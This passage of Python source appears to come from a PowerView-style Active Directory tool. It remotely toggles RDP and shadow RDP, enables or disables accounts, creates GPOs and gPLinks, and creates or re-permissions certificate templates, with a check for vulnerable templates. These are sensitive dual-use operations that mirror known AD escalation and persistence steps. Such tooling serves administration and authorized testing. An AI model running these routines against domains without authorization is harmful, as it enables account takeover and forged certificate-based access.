					logging.error(f"[Enable-RDP] Failed to disable restricted admin on {computer}")
				succeed = succeed and ra_ok
			except Exception as e:
				succeed = False
				logging.error(f"[Enable-RDP] Failed to disable restricted admin on {computer}: {e}")
			finally:
				if dce is not None:
					try:
						dce.disconnect()
					except Exception:
						pass

		return succeed

	def disable_rdp(self, computer=None, no_verify=False, disable_restricted_admin=False, args=None):
		RemoteOperations = _lazy('RemoteOperations')
		computer = args.computer if hasattr(args, 'computer') and args.computer else computer
		no_verify = args.no_verify if hasattr(args, 'no_verify') and args.no_verify else no_verify
		disable_restricted_admin = args.disable_restricted_admin if hasattr(args, 'disable_restricted_admin') and args.disable_restricted_admin else disable_restricted_admin

		identity = self._resolve_host(computer)
		if not identity:
			logging.error(f"[Disable-RDP] Failed to resolve hostname {computer}")
			return False

		if not no_verify:
			if not check_tcp_port(identity, 3389, timeout=10, retries=1, retry_delay=0.3):
				logging.error(f"[Disable-RDP] {computer} RDP port 3389 is already closed")
				return False
		
		dce = None
		try:
			reg = RemoteOperations(self.conn)
			dce = reg.connect(identity)
			succeed = bool(reg.add(dce, 'HKLM\\System\\CurrentControlSet\\Control\\Terminal Server', 'fDenyTSConnections', 'REG_DWORD', "1"))
			if succeed:
				logging.info(f"[Disable-RDP] RDP disabled on {computer}")
			else:
				logging.error(f"[Disable-RDP] Failed to disable RDP on {computer}")
			return succeed
		except Exception as e:
			if self.args.stack_trace:
				raise e
			else:
				logging.error(f"[Disable-RDP] Failed to disable RDP on {computer}: {e}")
			return False
		finally:
			if dce is not None:
				try:
					dce.disconnect()
				except Exception:
					pass

	def enable_shadow_rdp(self, computer=None, args=None):
		RemoteOperations = _lazy('RemoteOperations')
		computer = args.computer if hasattr(args, 'computer') and args.computer else computer

		identity = self._resolve_host(computer)
		if not identity:
			logging.error(f"[Enable-ShadowRDP] Failed to resolve hostname {computer}")
			return False

		dce = None
		try:
			reg = RemoteOperations(self.conn)
			dce = reg.connect(identity)
			succeed = reg.add(dce, 'HKLM\\Software\\Policies\\Microsoft\\Windows NT\\Terminal Services', 'Shadow', 'REG_DWORD', "2")
		except Exception as e:
			if self.args.stack_trace:
				raise e
			else:
				logging.error(f"[Enable-ShadowRDP] Failed to enable Shadow RDP on {computer}: {e}")
			return False
		finally:
			if dce is not None:
				try:
					dce.disconnect()
				except Exception:
					pass

		if succeed:
			logging.info(f"[Enable-ShadowRDP] Shadow RDP enabled on {computer}")
		else:
			logging.error(f"[Enable-ShadowRDP] Failed to enable Shadow RDP on {computer}")
			return False
		return True

	def disable_shadow_rdp(self, computer=None, args=None):
		RemoteOperations = _lazy('RemoteOperations')
		computer = args.computer if hasattr(args, 'computer') and args.computer else computer

		identity = self._resolve_host(computer)
		if not identity:
			logging.error(f"[Disable-ShadowRDP] Failed to resolve hostname {computer}")
			return False

		dce = None
		try:
			reg = RemoteOperations(self.conn)
			dce = reg.connect(identity)
			succeed = reg.add(dce, 'HKLM\\Software\\Policies\\Microsoft\\Windows NT\\Terminal Services', 'Shadow', 'REG_DWORD', "0")
		except Exception as e:
			if self.args.stack_trace:
				raise e
			else:
				logging.error(f"[Disable-ShadowRDP] Failed to disable Shadow RDP on {computer}: {e}")
			return False
		finally:
			if dce is not None:
				try:
					dce.disconnect()
				except Exception:
					pass

		if succeed:
			logging.info(f"[Disable-ShadowRDP] Shadow RDP disabled on {computer}")
			return True
		else:
			logging.error(f"[Disable-ShadowRDP] Failed to disable Shadow RDP on {computer}")
			return False

	def enable_adaccount(self, identity=None, searchbase=None, no_cache=False, args=None):
		no_cache = args.no_cache if hasattr(args, 'no_cache') and args.no_cache else no_cache
		if not searchbase:
			searchbase = args.searchbase if hasattr(args, 'searchbase') and args.searchbase else self.root_dn
		identity_values = self._resolve_identity_values(identity, args)
		if len(identity_values) > 1:
			results = []
			for ident in identity_values:
				results.append(self.enable_adaccount(identity=ident, searchbase=searchbase, no_cache=no_cache, args=args))
			return all(result is True for result in results)
		identity = identity_values[0] if identity_values else None
		
		identity_object = self.get_domainobject(identity=identity, searchbase=searchbase, properties=["distinguishedName","sAMAccountName","userAccountControl"], no_cache=no_cache, raw=True)
		if len(identity_object) > 1:
			logging.error(f"[Enable-ADAccount] More then one identity found. Use distinguishedName instead.")
			return False
		elif len(identity_object) == 0:
			logging.error(f"[Enable-ADAccount] Identity {identity} not found in domain")
			return False

		identity_dn = identity_object[0].get("attributes",{}).get("distinguishedName")
		identity_san = identity_object[0].get("attributes",{}).get("sAMAccountName")
		identity_uac = identity_object[0].get("raw_attributes",{}).get("userAccountControl")

		logging.debug(f"[Enable-ADAccount] Identity {identity_san} found in domain")

		if isinstance(identity_uac, list):
			identity_uac = identity_uac[0] if identity_uac else None
		if identity_uac is None:
			logging.error(f"[Enable-ADAccount] Account {identity_san} has no userAccountControl attribute")
			return False
		uac_val = int(identity_uac)

		if not (uac_val & 0x00000002):
			logging.warning(f"[Enable-ADAccount] Account {identity_san} is not in disabled state.")
			return False

		new_uac = uac_val & ~0x00000002
		succeed = self.set_domainobject(
			identity_dn,
			_set={
				'attribute': 'userAccountControl',
				'value': new_uac
			},
		)

		if succeed:
			logging.info(f"[Enable-ADAccount] Account {identity_san} enabled")
			return True
		else:
			logging.info(f"[Enable-ADAccount] Failed to enable {identity_san}")
			return False

	def disable_adaccount(self, identity=None, searchbase=None, no_cache=False, args=None):
		no_cache = args.no_cache if hasattr(args, 'no_cache') and args.no_cache else no_cache
		if not searchbase:
			searchbase = args.searchbase if hasattr(args, 'searchbase') and args.searchbase else self.root_dn
		identity_values = self._resolve_identity_values(identity, args)
		if len(identity_values) > 1:
			results = []
			for ident in identity_values:
				results.append(self.disable_adaccount(identity=ident, searchbase=searchbase, no_cache=no_cache, args=args))
			return all(result is True for result in results)
		identity = identity_values[0] if identity_values else None
		
		identity_object = self.get_domainobject(identity=identity, searchbase=searchbase, properties=["distinguishedName","sAMAccountName","userAccountControl"], no_cache=no_cache, raw=True)
		if len(identity_object) > 1:
			logging.error(f"[Disable-ADAccount] More then one identity found. Use distinguishedName instead.")
			return False
		elif len(identity_object) == 0:
			logging.error(f"[Disable-ADAccount] Identity {identity} not found in domain")
			return False
		
		identity_dn = identity_object[0].get("attributes",{}).get("distinguishedName")
		identity_san = identity_object[0].get("attributes",{}).get("sAMAccountName")
		identity_uac = identity_object[0].get("raw_attributes",{}).get("userAccountControl")

		logging.debug(f"[Disable-ADAccount] Identity {identity_san} found in domain")

		if isinstance(identity_uac, list):
			identity_uac = identity_uac[0] if identity_uac else None
		if identity_uac is None:
			logging.error(f"[Disable-ADAccount] Account {identity_san} has no userAccountControl attribute")
			return False
		uac_val = int(identity_uac)

		if uac_val & 0x00000002:
			logging.warning(f"[Disable-ADAccount] Account {identity_san} is already disabled.")
			return False

		new_uac = uac_val | 0x00000002
		succeed = self.set_domainobject(
			identity_dn,
			_set={
				'attribute': 'userAccountControl',
				'value': new_uac
			},
		)

		if succeed:
			logging.info(f"[Disable-ADAccount] Account {identity_san} disabled")
			return True
		else:
			logging.info(f"[Disable-ADAccount] Failed to disable {identity_san}")
			return False

	def enable_efsrpc(self, computer=None, port=135, args=None):
		EFS_UUID = _lazy('EFS_UUID')
		computer = args.computer if hasattr(args, 'computer') and args.computer else computer
		port = args.port if hasattr(args, 'port') and args.port else port
		
		target = self._resolve_host(computer)
		if not target:
			logging.error(f"[Enable-EFSRPC] Failed to resolve hostname {computer}")
			return False
		
		if computer and computer.casefold() != target.casefold():
			logging.debug(f"[Enable-EFSRPC] Resolved hostname to IP: {target}")
		
		logging.debug(f"[Enable-EFSRPC] Connecting to {target}")

		try:
			dce = self.conn.get_dynamic_endpoint(EFS_UUID, target, port=port)
		except Exception as e:
			logging.error("[Enable-EFSRPC] Failed to enable EFSRPC on %s: %s" % (target, e))
			return False

		if dce is None:
			logging.error("[Enable-EFSRPC] Failed to enable EFSRPC on %s" % (target))
			return False

		logging.info("[Enable-EFSRPC] Successfully enabled EFSRPC on %s" % (target))
		return True
		

	def add_domaingpo(self, identity, description=None, basedn=None, linkto=None, args=None):
		linkto = getattr(args, 'linkto', None) or linkto
		identity_values = self._resolve_identity_values(identity, args)
		if len(identity_values) > 1:
			results = []
			for ident in identity_values:
				results.append(self.add_domaingpo(ident, description=description, basedn=basedn, linkto=linkto, args=args))
			return all(result is True for result in results)
		identity = identity_values[0] if identity_values else None
		name = '{%s}' % get_uuid(upper=True)

		basedn = "CN=Policies,CN=System,%s" % (self.root_dn) if not basedn else basedn
		dn_exist = self.get_domainobject(identity=basedn)
		if not dn_exist:
			logging.error(f"[Add-DomainGPO] DN {basedn} not found in domain")
			return False

		# adding new folder policy folder in sysvol share
		dc = None
		dcs = self.get_domaincontroller(properties=['dnsHostName'])
		if len(dcs) == 0:
			logging.warning("[Add-DomainGPO] No domain controller found in ldap. Using domain as address")
		elif dcs[0].get("attributes").get("dnsHostName"):
			logging.debug("[Add-DomainGPO] Found %d domain controller(s). Using the first one" % len(dcs))
			dc = dcs[0].get("attributes").get("dnsHostName")

		if not dc:
			dc = self.domain
		
		if not self.use_kerberos:
			logging.debug("[Add-DomainGPO] Resolving hostname to IP")
			dc = host2ip(dc, self.nameserver, 3, use_system_ns=self.use_system_nameserver)
		if not dc:
			logging.error("[Add-DomainGPO] Failed to resolve domain controller address")
			return False

		share = "SYSVOL"
		policy_path = "/%s/Policies/%s" % (
			self.domain,
			name
		)
		smbconn = self.conn.init_smb_session(dc)
		try:
			tid = smbconn.connectTree(share)
		except Exception as e:
			logging.error("[Add-DomainGPO] Failed to connect to SYSVOL share")
			return False

		try:
			logging.debug("[Add-DomainGPO] Creating directories in %s" % (policy_path))
			smbconn.createDirectory(share, policy_path)
			smbconn.createDirectory(share, policy_path + "/Machine")
			smbconn.createDirectory(share, policy_path + "/User")
		except Exception as e:
			logging.error("[Add-DomainGPO] Failed to create policy directory in SYSVOL")
			logging.error(str(e))
			return False

		logging.debug("[Add-DomainGPO] Writing default GPT.INI file")
		gpt_ini_content = b"[General]\r\nVersion=0\r\n"
		try:
			fid = smbconn.createFile(tid, policy_path + "/GPT.ini")
		except Exception as e:
			logging.error("[Add-DomainGPO] Failed to create gpt.ini file in %s" % (policy_path))
			return False
		try:
			smbconn.writeFile(tid, fid, gpt_ini_content)
		except Exception as e:
			logging.error("[Add-DomainGPO] Failed to write gpt.ini file in %s" % (policy_path))
			return False
		finally:
			try:
				smbconn.closeFile(tid, fid)
			except Exception:
				pass
		logging.info("[Add-DomainGPO] SYSVOL policy folder successfully created!")

		dn = "CN=%s,%s" % (name, basedn)
		logging.debug(f"[Add-DomainGPO] Adding GPO with dn: {dn}")

		gpo_data = {
			'displayName':identity,
			'name': name,
			'gPCFunctionalityVersion': 2,
			'gPCFileSysPath': "\\\\%s\\SysVol%s" % (self.domain, policy_path.replace("/","\\"))
		}

		if description:
			gpo_data['description'] = description

		self.ldap_session.add(dn, ['top','container','groupPolicyContainer'], gpo_data)
		if self.ldap_session.result['result'] != 0:
			logging.error(f"[Add-DomainGPO] Failed to create {identity} GPO ({self.ldap_session.result['description']})")
			try:
				smbconn.deleteFile(share, policy_path + "/GPT.ini")
				for folder in ("/Machine", "/User", ""):
					smbconn.deleteDirectory(share, policy_path + folder)
				logging.debug("[Add-DomainGPO] Removed the SYSVOL folder of the failed GPO")
			except Exception as e:
				logging.warning(f"[Add-DomainGPO] Could not remove SYSVOL folder {policy_path}: {e}")
			return False
		logging.info(f"[Add-DomainGPO] Added new {identity} GPO object")

		if linkto:
			if self.add_gplink(guid=name, targetidentity=linkto) is not True:
				logging.warning(f"[Add-DomainGPO] {identity} was created but could not be linked to {linkto}")
		return True

	def add_domainou(self, identity, basedn=None, protected=False, args=None):
		protected = getattr(args, 'protectedfromaccidentaldeletion', False) or protected
		identity_values = self._resolve_identity_values(identity, args)
		if len(identity_values) > 1:
			results = []
			for ident in identity_values:
				results.append(self.add_domainou(ident, basedn=basedn, protected=protected, args=args))
			return all(result is True for result in results)
		identity = identity_values[0] if identity_values else None
		basedn = self.root_dn if not basedn else basedn

		dn_exist = self.get_domainobject(identity=basedn)
		if not dn_exist:
			logging.error(f"[Add-DomainOU] DN {basedn} not found in domain")
			return False

		dn = f"OU={escape_rdn(identity)},{basedn}"
		logging.debug(f"[Add-DomainOU] OU distinguishedName: {dn}")
		
		ou_data = {
				'name': identity,
				}
		object_class = ['organizationalUnit']

		self.ldap_session.add(dn, object_class, ou_data)
		if self.ldap_session.result['result'] != 0:
			logging.error(f"[Add-DomainOU] Failed to create {identity} OU ({self.ldap_session.result['description']})")
			return False
		logging.info(f"[Add-DomainOU] Added new {identity} OU")

		if protected:
			logging.info("[Add-DomainOU] Protect accidental deletion enabled")
			if self.add_domainobjectacl(dn, "Everyone", rights="immutable", ace_type="denied") is not True:
				logging.warning(f"[Add-DomainOU] {dn} was created but could not be protected from accidental deletion")
		return True

	def remove_domainou(self, identity, searchbase=None, sd_flag=None, args=None):
		if not searchbase:
			searchbase = args.searchbase if hasattr(args, 'searchbase') and args.searchbase else self.root_dn
		identity_values = self._resolve_identity_values(identity, args)
		if len(identity_values) > 1:
			results = []
			for ident in identity_values:
				results.append(self.remove_domainou(ident, searchbase=searchbase, sd_flag=sd_flag, args=args))
			return all(result is True for result in results)
		identity = identity_values[0] if identity_values else None

		# verify if the ou exists
		targetobject = self.get_domainobject(identity=identity, ldap_filter="(objectClass=organizationalUnit)", searchbase=searchbase, properties=['distinguishedName'], sd_flag=sd_flag)
		if len(targetobject) > 1:
			logging.error(f"[Remove-DomainOU] More than one object found")
			return False
		elif len(targetobject) == 0:
			logging.error(f"[Remove-DomainOU] {identity} not found in domain")
			return False

		# set the object new dn
		if isinstance(targetobject, list):
			targetobject_dn = targetobject[0]["attributes"]["distinguishedName"]
		else:
			targetobject_dn = targetobject["attributes"]["distinguishedName"]

		logging.debug(f"[Remove-DomainOU] Removing {targetobject_dn}")

		succeeded = self.ldap_session.delete(targetobject_dn)

		if not succeeded:
			logging.error(f"[Remove-DomainOU] Failed to delete OU ({self.ldap_session.result['message']})")
			return False
		else:
			logging.info("[Remove-DomainOU] Success! Deleted the OU")
			return True

	def remove_gplink(self, guid, targetidentity, targetsearchbase=None, gposearchbase=None, sd_flag=None, args=None):
		if not targetsearchbase:
			targetsearchbase = args.targetsearchbase if hasattr(args, 'targetsearchbase') and args.targetsearchbase else self.root_dn
		if not gposearchbase:
			gposearchbase = args.gposearchbase if hasattr(args, 'gposearchbase') and args.gposearchbase else self.root_dn

		# verify that the gpidentity exists
		gpo = self.get_domaingpo(identity=guid, properties=[
			'name',
			'distinguishedName',
			],
			searchbase=gposearchbase,
		)
		if len(gpo) > 1:
			logging.error("[Remove-GPLink] More than one GPO found")
			return False
		elif len(gpo) == 0:
			logging.error("[Remove-GPLink] GPO not found in domain")
			return False

		if isinstance(gpo, list):
			gpidentity = gpo[0]["attributes"]["distinguishedName"]
			gpo_guid = gpo[0]["attributes"].get("name") or guid
		else:
			gpidentity = gpo["attributes"]["distinguishedName"]
			gpo_guid = gpo["attributes"].get("name") or guid

		logging.debug(f"[Remove-GPLink] Found GPO with GUID {gpidentity}")

		# verify that the target identity exists
		target_identity = self.get_domainobject(identity=targetidentity, properties=[
			'distinguishedName',
			'gPLink',
			],
			searchbase=targetsearchbase,
			sd_flag=sd_flag,
			no_cache=True
			)
		if len(target_identity) > 1:
			logging.error("[Remove-GPLink] More than one principal identity found")
			return False
		elif len(target_identity) == 0:
			logging.error("[Remove-GPLink] Principal identity not found in domain")
			return False

		if isinstance(target_identity, list):
			targetidentity_dn = target_identity[0]["attributes"]["distinguishedName"]
			targetidentity_gplink = target_identity[0]["attributes"].get("gPLink")
		else:
			targetidentity_dn = target_identity["attributes"]["distinguishedName"]
			targetidentity_gplink = target_identity["attributes"].get("gPLink")

		logging.debug(f"[Remove-GPLink] Found target identity {targetidentity_dn}")

		if not targetidentity_gplink:
			logging.error("[Remove-GPLink] Principal identity doesn't have any linked GPO")
			return False

		# parsing gPLink attribute and remove selected gpo
		pattern = r"(?<=\[).*?(?=\])"
		new_gplink = ""
		gplinks = re.findall(pattern, targetidentity_gplink)
		for link in gplinks:
			link_lower = link.lower()
			if gpidentity.lower() not in link_lower and gpo_guid.lower() not in link_lower:
				new_gplink += "[%s]" % (link)
		
		if new_gplink:
			succeed = self.set_domainobject(  
									targetidentity_dn,
									_set = {
											'attribute': 'gPLink',
											'value': [new_gplink]
										},
									searchbase=targetsearchbase
								  )
		else:
			succeed = self.set_domainobject(  
									targetidentity_dn,
									clear = "gPLink",
									searchbase=targetsearchbase
								  )

		if succeed:
			logging.info(f"[Remove-GPLink] Successfully modified gPLink on {targetidentity_dn} OU")
			return True
		else:
			logging.error(f"[Remove-GPLink] Failed to modify gPLink on {targetidentity_dn} OU")
			return False

	def add_gplink(self, guid, targetidentity, link_enabled="Yes", enforced="No", targetsearchbase=None, gposearchbase=None, sd_flag=None, args=None):
		if not targetsearchbase:
			targetsearchbase = args.targetsearchbase if hasattr(args, 'targetsearchbase') and args.targetsearchbase else self.root_dn
		if not gposearchbase:
			gposearchbase = args.gposearchbase if hasattr(args, 'gposearchbase') and args.gposearchbase else self.root_dn

		# verify that the gpidentity exists
		gpo = self.get_domaingpo(identity=guid, properties=[
			'name',
			'distinguishedName',
			],
			searchbase=gposearchbase,
		)
		if len(gpo) > 1:
			logging.error("[Add-GPLink] More than one GPO found")
			return False
		elif len(gpo) == 0:
			logging.error("[Add-GPLink] GPO not found in domain")
			return False

		if isinstance(gpo, list):
			gpidentity_dn = gpo[0]["attributes"]["distinguishedName"]
		else:
			gpidentity_dn = gpo["attributes"]["distinguishedName"]

		logging.debug(f"[Add-GPLink] Found GPO with GUID {gpidentity_dn}")

		# verify that the target identity exists
		target_identity = self.get_domainobject(identity=targetidentity, properties=[
			'distinguishedName',
			'gPLink',
			],
			searchbase=targetsearchbase,
			sd_flag=sd_flag,
			no_cache=True
			)
		if len(target_identity) > 1:
			logging.error("[Add-GPLink] More than one principal identity found")
			return False
		elif len(target_identity) == 0:
			logging.error("[Add-GPLink] Principal identity not found in domain")
			return False

		if isinstance(target_identity, list):
			targetidentity_dn = target_identity[0]["attributes"]["distinguishedName"]
			targetidentity_gplink = target_identity[0]["attributes"].get("gPLink")
		else:
			targetidentity_dn = target_identity["attributes"]["distinguishedName"]
			targetidentity_gplink = target_identity["attributes"].get("gPLink")

		logging.debug(f"[Add-GPLink] Found target identity {targetidentity_dn}")
		
		logging.warning(f"[Add-GPLink] Adding new GPLink to {targetidentity_dn}")

		attr = "0"
		if enforced.casefold() == "Yes".casefold():
			if link_enabled.casefold() == "Yes".casefold():
				attr = "2"
			elif link_enabled.casefold() == "No".casefold():
				attr = "3"
		elif enforced.casefold() == "No".casefold():
			if link_enabled.casefold() == "Yes".casefold():
				attr = "0"
			elif link_enabled.casefold() == "No".casefold():
				attr = "1"

		gpidentity = "[LDAP://%s;%s]" % (gpidentity_dn, attr)

		if targetidentity_gplink:
			if gpidentity_dn.lower() in targetidentity_gplink.lower():
				logging.error("[Add-GPLink] gPLink attribute already exists")
				return False

			logging.debug("[Add-GPLink] gPLink attribute already populated. Appending new gPLink...")
			targetidentity_gplink += gpidentity
		else:
			targetidentity_gplink = gpidentity

		if self.args.debug:
			logging.debug(f"[Add-GPLink] gPLink value: {gpidentity}")

		succeed = self.set_domainobject(  
								targetidentity_dn,
								_set = {
										'attribute': 'gPLink',
										'value': [targetidentity_gplink]
									},
								searchbase=targetsearchbase
							  )

		if succeed:
			logging.info(f"[Add-GPLink] Successfully added gPLink to {targetidentity_dn} OU")
			return True
		else:
			logging.error(f"[Add-GPLink] Failed to add gPLink to {targetidentity_dn} OU")
			return False

	def add_domaincatemplateacl(self, name, principalidentity, rights=None, ca_fetch=None, args=None):
		CAEnum = _lazy('CAEnum')
		PARSE_TEMPLATE = _lazy('PARSE_TEMPLATE')
		if not rights:
			if args and hasattr(args, 'rights') and args.rights:
				rights = args.rights
			else:
				rights = 'all'

		principal_identity = self.get_domainobject(identity=principalidentity, properties=[
			'objectSid',
			'distinguishedName',
			'sAMAccountName'
		])
		if len(principal_identity) > 1:
			logging.error("[Add-DomainCATemplateAcl] More than one target identity found")
			return
		elif len(principal_identity) == 0:
			logging.error("[Add-DomainCATemplateAcl] Target identity not found in domain")
			return

		logging.debug(f"[Add-DomainCATemplateAcl] Found target identity {principal_identity[0].get('attributes').get('sAMAccountName')}")

		if not ca_fetch:
			ca_fetch = CAEnum(self)

		template = ca_fetch.get_certificate_templates(identity=name)
		
		if len(template) == 0:
			logging.error(f"[Add-DomainCATemplateAcl] {name} template not found in domain")
			return
		elif len(template) > 1:
			logging.error("[Add-DomainCATemplateAcl] Multiple templates found")
			return

		logging.debug(f"[Add-DomainCATemplateAcl] Template {name} exists")

		username = self.whoami.split('\\')[1] if "\\" in self.whoami else self.whoami
		entries = self.get_domainobject(identity=username, properties=['objectSid'])
		if len(entries) == 0:
			logging.error(f"[Add-DomainCATemplateAcl] Current user {username} not found")
			return False
		elif len(entries) > 1:
			logging.error(f"[Add-DomainCATemplateAcl] More than one current user {username} found")
			return False
		current_user_sid = entries[0].get("attributes", {}).get("objectSid")
		
		if not current_user_sid:
			logging.error(f"[Add-DomainCATemplateAcl] Current user {username} has no objectSid")
			return False
		template_parser = PARSE_TEMPLATE(template[0].get('attributes', {}), current_user_sid=current_user_sid, ldap_session=self.ldap_session)
		secDesc = template_parser.modify_dacl(principal_identity[0].get('attributes').get('objectSid'), rights)
		succeed = self.set_domainobject(  
								name,
								_set = {
										'attribute': 'nTSecurityDescriptor',
										'value': [secDesc]
									},
								searchbase=f"CN=Certificate Templates,CN=Public Key Services,CN=Services,{self.configuration_dn}",
								sd_flag = 0x04
							  )
		if succeed:
			logging.info(f"[Add-DomainCATemplateAcl] Successfully modified {name} template acl")
			return True
		else:
			logging.error(f"[Add-DomainCATemplateAcl] Failed to modify {name} template ACL")
			return False

	def add_domaincatemplate(self, displayname, name=None, args=None):
		CAEnum = _lazy('CAEnum')
		UTILS = _lazy('UTILS')
		ca_fetch = CAEnum(self)

		if not name:
			logging.debug("[Add-DomainCATemplate] No certificate name given, using DisplayName instead")
			name = displayname.replace(" ","").strip()

		# check if template exists
		ex_templates = ca_fetch.get_certificate_templates(identity=name)
		if len(ex_templates) > 0:
			logging.error(f"[Add-DomainCATemplate] Template {name} already exists")
			return False

		duplicate = getattr(args, 'duplicate', None)
		if duplicate:
			# query for other cert template
			entries = ca_fetch.get_certificate_templates(identity=duplicate, properties=['*'])
			if len(entries) > 1:
				logging.error("[Add-DomainCATemplate] More than one certificate templates found")
				return False
			elif len(entries) == 0:
				logging.error("[Add-DomainCATemplate] No certificate template found")
				return False

			src_attrs = entries[0].get('attributes', {})
			def _int_attr(attr_name, default):
				val = src_attrs.get(attr_name)
				return int(val) if val is not None else default

			logging.info(f"[Add-DomainCATemplate] Duplicating existing template {duplicate} properties")
			default_template = {
				'DisplayName': displayname,
				'name': name,
				'msPKI-Certificate-Name-Flag': _int_attr('msPKI-Certificate-Name-Flag', 1),
				'msPKI-Enrollment-Flag': _int_attr('msPKI-Enrollment-Flag', 41),
				'revision': _int_attr('revision', 3),
				'pKIDefaultKeySpec': _int_attr('pKIDefaultKeySpec', 1),
				'msPKI-RA-Signature': _int_attr('msPKI-RA-Signature', 0),
				'pKIMaxIssuingDepth': _int_attr('pKIMaxIssuingDepth', 0),
				'msPKI-Template-Schema-Version': _int_attr('msPKI-Template-Schema-Version', 1),
				'msPKI-Template-Minor-Revision': _int_attr('msPKI-Template-Minor-Revision', 1),
				'msPKI-Private-Key-Flag': _int_attr('msPKI-Private-Key-Flag', 16842768),
				'msPKI-Minimal-Key-Size': _int_attr('msPKI-Minimal-Key-Size', 2048),
				"pKICriticalExtensions": src_attrs.get('pKICriticalExtensions') or ["2.5.29.19", "2.5.29.15"],
				"pKIExtendedKeyUsage": src_attrs.get('pKIExtendedKeyUsage') or ["1.3.6.1.4.1.311.10.3.4", "1.3.6.1.5.5.7.3.4", "1.3.6.1.5.5.7.3.2"],
				'nTSecurityDescriptor': src_attrs.get('nTSecurityDescriptor'),
				"pKIExpirationPeriod": src_attrs.get('pKIExpirationPeriod'),
				"pKIOverlapPeriod": src_attrs.get('pKIOverlapPeriod'),
				"pKIDefaultCSPs": src_attrs.get('pKIDefaultCSPs') or b"1,Microsoft Enhanced Cryptographic Provider v1.0",
			}
		else:
			default_template = {
				'DisplayName': displayname,
				'name': name,
				'msPKI-Certificate-Name-Flag' : 1,
				'msPKI-Enrollment-Flag': 41,
				'revision': 3,
				'pKIDefaultKeySpec': 1,
				'msPKI-RA-Signature': 0,
				'pKIMaxIssuingDepth': 0,
				'msPKI-Template-Schema-Version': 1,
				'msPKI-Template-Minor-Revision': 1,
				'msPKI-Private-Key-Flag': 16842768,
				'msPKI-Minimal-Key-Size': 2048,
				"pKICriticalExtensions": ["2.5.29.19", "2.5.29.15"],
				"pKIExtendedKeyUsage": [
					"1.3.6.1.4.1.311.10.3.4",
					"1.3.6.1.5.5.7.3.4",
					"1.3.6.1.5.5.7.3.2"
				],
				"pKIExpirationPeriod": b"\x00@\x1e\xa4\xe8e\xfa\xff",
				"pKIOverlapPeriod": b"\x00\x80\xa6\n\xff\xde\xff\xff",
				"pKIDefaultCSPs": b"1,Microsoft Enhanced Cryptographic Provider v1.0",
			}

		# create certiciate template
		# create oid
		oids = ca_fetch.get_issuance_policies()

		if len(oids) == 0:
			logging.error("[Add-DomainCATemplate] No Forest OID found in domain")
			return False

		# Get the forest OID from the OID container itself, not from a specific template
		forest_oid = None
		for oid in oids:
			if 'attributes' in oid and 'msPKI-Cert-Template-OID' in oid['attributes'] and not oid['attributes'].get('displayName'):
				forest_oid = oid['attributes']['msPKI-Cert-Template-OID']
				break
		
		if not forest_oid:
			# Fallback to the first OID if we couldn't find the container OID
			forest_oid = oids[0]['attributes']['msPKI-Cert-Template-OID']
		
		template_oid, template_name = UTILS.get_template_oid(forest_oid)
		if not ca_fetch.add_oid(template_name, template_oid):
			logging.error(f"[Add-DomainCATemplate] Error adding new template OID ({self.ldap_session.result['description']})")
			return False

		default_template['msPKI-Cert-Template-OID'] = template_oid
		logging.info(f"[Add-DomainCATemplate] Added new template OID {template_oid}")

		template_base = f"CN={escape_rdn(name)},CN=Certificate Templates,CN=Public Key Services,CN=Services,{self.configuration_dn}"
		self.ldap_session.add(template_base, ['top','pKICertificateTemplate'], default_template)
		if self.ldap_session.result['result'] == 0:
			logging.info(f"[Add-DomainCATemplate] Added new certificate template {name}")
		else:
			logging.error(f"[Add-DomainCATemplate] Failed to create certiciate template {name} ({self.ldap_session.result['description']})")
			return False

		# set acl for the template
		if not duplicate:
			cur_user = self.whoami.split('\\')[1] if "\\" in self.whoami else self.whoami
			logging.debug("[Add-DomainCATemplate] Modifying template ACL for current user")
			if not self.add_domaincatemplateacl(name,cur_user,ca_fetch=ca_fetch):
				logging.debug("[Add-DomainCATemplate] Failed to modify template ACL. Skipping...")

		# issue certificate
		cas = ca_fetch.fetch_enrollment_services()
		if not cas:
			logging.warning("[Add-DomainCATemplate] Template created, but no CAs found to issue it")
			return True
		succeed = True
		for ca in cas:
			ca_dn = ca.get('attributes').get('distinguishedName')
			ca_name = ca.get('attributes').get('name')
			logging.debug(f"[Add-DomainCATemplate] Issuing certificate template to {ca_name}")
			issued = self.set_domainobject(
						ca_name,
						append={
							'attribute': 'certificateTemplates',
							'value': [name]
						},
						searchbase = ca_dn
					)

			if issued:
				logging.info(f"[Add-DomainCATemplate] Template {name} issued!")
			else:
				logging.error("[Add-DomainCATemplate] Failed to issue template")
				succeed = False

		return succeed

	def get_domaincatemplate(self, args=None, properties=None, identity=None, vulnerable=False, searchbase=None, resolve_sids=False, no_cache=False, no_vuln_check=False, raw=False):
		CAEnum = _lazy('CAEnum')
		PARSE_TEMPLATE = _lazy('PARSE_TEMPLATE')
		sid_cache = {}
		def _resolve_sid(sid):
			if sid not in sid_cache:
				sid_cache[sid] = self.convertfrom_sid(sid)
			return sid_cache[sid]

		def list_sids(sids: List[str], resolve=True):
			sids_mapping = [
				"'%s'" % (_resolve_sid(sid) if resolve else sid)
				for sid in sids
			]
			if len(sids_mapping) == 1:
				return sids_mapping[0]

			return ", ".join(sids_mapping[:-1]) + " and " + sids_mapping[-1]

		def_prop = [
			"objectClass",
			"cn",
			"distinguishedName",
			"name",
			"displayName",
			"pKIExpirationPeriod",
			"pKIOverlapPeriod",
			"msPKI-Enrollment-Flag",
			"msPKI-Private-Key-Flag",
			"msPKI-Certificate-Name-Flag",
			"msPKI-Cert-Template-OID",
			"msPKI-RA-Signature",
			"pKIExtendedKeyUsage",
			"nTSecurityDescriptor",
			"objectGUID",
			"msPKI-Template-Schema-Version",
			"msPKI-Certificate-Policy",
			"msPKI-Minimal-Key-Size"
		]

		if identity is None and args and hasattr(args, 'identity') and args.identity:
			identity = args.identity

		if not searchbase:
			searchbase = args.searchbase if hasattr(args, 'searchbase') and args.searchbase else f"CN=Certificate Templates,CN=Public Key Services,CN=Services,{self.configuration_dn}"
		no_cache = args.no_cache if hasattr(args, 'no_cache') and args.no_cache else no_cache
		no_vuln_check = args.no_vuln_check if hasattr(args, 'no_vuln_check') and args.no_vuln_check else no_vuln_check
		raw = args.raw if hasattr(args, 'raw') and args.raw else raw
		resolve_sids = args.resolve_sids if hasattr(args, 'resolve_sids') and args.resolve_sids else resolve_sids
		args_enabled = args.enabled if hasattr(args, 'enabled') and args.enabled else False
		args_vulnerable = args.vulnerable if hasattr(args, 'vulnerable') and args.vulnerable else vulnerable

		entries = []
		template_guids = set()
		ca_fetch = CAEnum(self)

		templates = ca_fetch.get_certificate_templates(
			def_prop,
			searchbase,
			identity,
